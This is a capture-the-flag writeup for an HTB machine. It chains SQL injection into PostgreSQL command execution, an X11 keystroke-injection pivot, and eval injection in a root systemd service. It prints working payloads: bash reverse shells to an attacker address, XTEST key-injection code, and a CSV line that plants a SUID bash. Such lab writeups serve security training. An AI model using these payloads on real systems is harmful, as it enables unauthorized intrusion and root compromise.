# DutyBound Linux Medium HTB Machine Writeup

## Summary

DutyBound is a Linux machine whose initial attack surface is a Flask self-checkout application called AirSnacks. The boarding-pass verification endpoint parses a BCBP string and records the result in PostgreSQL. One parsed field is inserted into an audit query without safe parameterization, allowing a stacked-query SQL injection.

The database role can execute server-side programs through PostgreSQL's `pg_execute_server_program` capability. This turns the SQL injection into a shell as `postgres` using `COPY ... TO PROGRAM`.

The `postgres` account can access the desktop X11 display used by the kiosk account. The display has permissive access control, and the openbox configuration binds `Ctrl+Alt+t` to launch an xterm. Injecting that shortcut and typing a reverse-shell command through XTEST produces a shell as `dutyfree-kiosk`.

Finally, `dutyfree-kiosk` belongs to `pos-ops`, which can modify a CSV watched by a root systemd path unit. The root service uses the CSV's first field in an unsafe `eval`. Command separators in that field execute as root, allowing a temporary SUID copy of Bash to be created.

The user and root flags were both submitted successfully and accepted by HTB. Flag values are intentionally omitted from this shared writeup.

## Scope

- HTB machine: DutyBound
- Target: `10.129.73.119`
- Web host: `airsnacks.htb`
- Callback address used during testing: `<VPN_IP>` (`10.10.14.10` in this run)
- Only the assigned HTB target and its in-scope virtual host were tested.

## 1. Reconnaissance

The initial scan found SSH and the web service:

```text
22/tcp  open  ssh    OpenSSH 8.9p1 Ubuntu
80/tcp  open  http   nginx 1.18.0
443/tcp open  https  nginx 1.18.0
```

Port 80 redirected to the HTTPS virtual host. The certificate and application title identified `airsnacks.htb`, so the hostname was added to the local resolver before continuing:

```text
10.129.73.119 airsnacks.htb
```

The application exposed a shopping flow with the following relevant pages:

```text
/browse
/cart
/checkout/boarding-pass
/checkout/boarding-pass/verify
```

The final endpoint accepts JSON containing a raw boarding pass:

```json
{"raw":"<BCBP string>"}
```

An active cart/session was required for the verification request to reach the parser.

Evidence from the scan and HTTP enumeration is preserved in:

- [Nmap output](../scans/tcp-focused-01.nmap)
- [HTTPS baseline](../evidence/https-443-baseline.body)
- [Application JavaScript](../evidence/app.js)

## 2. Constructing a valid BCBP input

The endpoint expects a fixed-format BCBP string. A minimal working value was assembled from a fixed segment and a conditional-data segment. The following generator produces a valid baseline request:

```python
fixed = (
    "M1"
    + "DOE/JOHN".ljust(20)
    + "E"
    + "ABC1234"
    + "JFK"
    + "LHR"
    + "BA".ljust(3)
    + "0123".ljust(5)
    + "123"
    + "Y"
    + "012A"
    + "0000 "
    + "1"
)

unique = "0" + "W" + "W" + "3250" + "B" + "BA " + "0000000000000"
data = ">5" + "18" + unique + "03" + "000"
raw = fixed + f"{len(data):02X}" + data

print(raw)
```

The important fields for reaching the database code were the airline code, flight number, origin, destination, and airline-use value. A normal request returned an eligibility response containing an audit reference and a signed JWT. The JWT was not needed for the exploit; it confirmed that parsing and persistence had completed.

## 3. Confirming the SQL injection

A single quote placed in the trailing airline-use field caused a PostgreSQL syntax error. The response included the generated `INSERT` statement, showing that the value was concatenated into the query:

```text
... 'BA', '', 137, 'TEST'')
```

The error was the expected PostgreSQL unterminated-quoted-string error. The injectable context could therefore be closed with a quote, followed by a second statement, and the remainder commented out.

The basic stacked-query shape was:

```text
X'); <second SQL statement>; --
```

The quote-based confirmation is recorded in [verify-sqli-quote.body](../evidence/verify-sqli-quote.body).

## 4. PostgreSQL-to-shell RCE

The database service account had the PostgreSQL `pg_execute_server_program` capability. PostgreSQL's `COPY ... TO PROGRAM` can therefore execute an operating-system command from SQL.

I used the following value in the injectable airline-use field, replacing `<VPN_IP>` with the VPN interface address and listening on TCP port `4444`:

```text
X'); COPY (SELECT '') TO PROGRAM 'bash -c ''bash -i >& /dev/tcp/<VPN_IP>/4444 0>&1'''; --
```

This produces the following effective SQL structure:

```sql
INSERT INTO bp_scan_audit (...) VALUES (..., 'X');
COPY (SELECT '') TO PROGRAM
  'bash -c ''bash -i >& /dev/tcp/<VPN_IP>/4444 0>&1''';
--')
```

The callback arrived as the PostgreSQL service account:

```text
uid=114(postgres) gid=121(postgres) groups=121(postgres)
hostname dutyfree-kiosk7
```

The SQL injection was thus upgraded from database-side query manipulation to OS command execution.

## 5. Pivot through the kiosk's X11 session

The PostgreSQL shell could access the local X11 display:

```bash
export DISPLAY=:0
xset q
```

`xset q` completed successfully, showing that the display did not require an additional Xauthority credential. Process enumeration showed an interactive kiosk session belonging to `dutyfree-kiosk`:

```text
/usr/bin/openbox --startup ...
/snap/firefox/.../firefox --kiosk https://airsnacks.htb
```

The installed Python X11 libraries also exposed the XTEST extension:

```bash
python3 -c 'import Xlib, Xlib.ext.xtest; print("X11_PY_OK")'
```

The openbox configuration bound `Ctrl+Alt+t` to `/usr/bin/xterm`. The shortcut was injected with XTEST, causing an xterm to be launched by the kiosk session rather than by `postgres`.

The general shortcut injection was:

```python
from Xlib import XK, display
from Xlib.ext import xtest

d = display.Display()

def key(name, down):
    code = d.keysym_to_keycode(XK.string_to_keysym(name))
    xtest.fake_input(d, 2 if down else 3, code)

for name in ("Control_L", "Alt_L", "t"):
    key(name, True)
for name in ("t", "Alt_L", "Control_L"):
    key(name, False)
d.sync()
```

After the xterm opened, a second XTEST helper typed the reverse shell into it. The helper mapped punctuation such as `/`, `.`, `-`, `>`, and `&` to their X11 keysyms and held Shift for the characters requiring it. For control characters, the modifier was held during the keypress; for example, Ctrl-U had to be sent as press-Control, press-U, release-U, release-Control.

The command typed into the xterm was:

```bash
bash -i >& /dev/tcp/<VPN_IP>/4445 0>&1
```

The second callback confirmed the identity transition:

```text
uid=1000(dutyfree-kiosk) gid=1000(dutyfree-kiosk) groups=1000(dutyfree-kiosk),1001(pos-ops)
pwd: /home/dutyfree-kiosk
```

The user flag was readable from:

```bash
cat /home/dutyfree-kiosk/user.txt
```

## 6. Writable duty-rate file and systemd trigger

The important group membership was `pos-ops`. The account could write the duty-rate data file:

```bash
stat -c '%A %U:%G %n' /opt/vrs/data/duty-rates.csv
```

Result:

```text
-rw-rw-r-- root:pos-ops /opt/vrs/data/duty-rates.csv
```

The systemd units revealed the trigger:

```ini
# /etc/systemd/system/vrs-duty-apply.path
[Path]
PathModified=/opt/vrs/data/duty-rates.csv
Unit=vrs-duty-apply.service
```

```ini
# /etc/systemd/system/vrs-duty-apply.service
[Service]
Type=oneshot
EnvironmentFile=/etc/airsnacksdf/db.env
ExecStart=/opt/vrs/bin/apply-duty-rates.sh
```

The service script validated only the numeric fields. It then evaluated the first CSV field:

```bash
while IFS=, read -r tax_class duty_pct vat_pct; do
    if ! [[ "$duty_pct" =~ ^[0-9]+$ && "$vat_pct" =~ ^[0-9]+$ ]]; then
        continue
    fi
    eval "${tax_class}=${duty_pct}"
done < "$RATES"
```

`tax_class` was not validated as a variable name. Since the file was group-writable and its modification triggered a root service, shell metacharacters in this field were sufficient for root command execution.

## 7. Root command execution

The first line of a temporary crafted CSV was:

```text
SPIRITS=45;cp /bin/bash /tmp/rootbash;chmod 4755 /tmp/rootbash;#,45,20
```

The script interpreted the line as follows:

```bash
eval "SPIRITS=45;cp /bin/bash /tmp/rootbash;chmod 4755 /tmp/rootbash;#=45"
```

The remaining rows were kept valid so that the service could complete normally:

```text
WINE,25,20
BEER,25,20
SOFT_DRINKS,20,20
SNACKS,20,20
CONFECTIONERY,20,20
WATER,0,0
```

After writing the CSV, the path unit triggered the service. The resulting file proved that the commands ran with root privileges:

```text
-rwsr-xr-x root root /tmp/rootbash
```

The SUID Bash copy was then used with the `-p` option to preserve effective privileges:

```bash
/tmp/rootbash -p -c 'id; hostname; cat /root/root.txt'
```

The output showed an effective UID of `0`, and the root flag was read successfully.
## Root cause summary

1. The boarding-pass audit query concatenated attacker-controlled parsed data, enabling stacked PostgreSQL statements.
2. The database role could execute server-side programs through PostgreSQL.
3. X11 access control allowed a low-privileged local process to interact with the kiosk desktop.
4. The kiosk user could modify data consumed by a root-triggered systemd service.
5. The service passed an untrusted CSV field to `eval`.

The most direct fixes are parameterized SQL, removing `pg_execute_server_program` from the application role, restricting X11 access with proper cookies and isolation, limiting write permissions on watched files, validating CSV field names, and removing `eval` in favor of explicit variable handling.
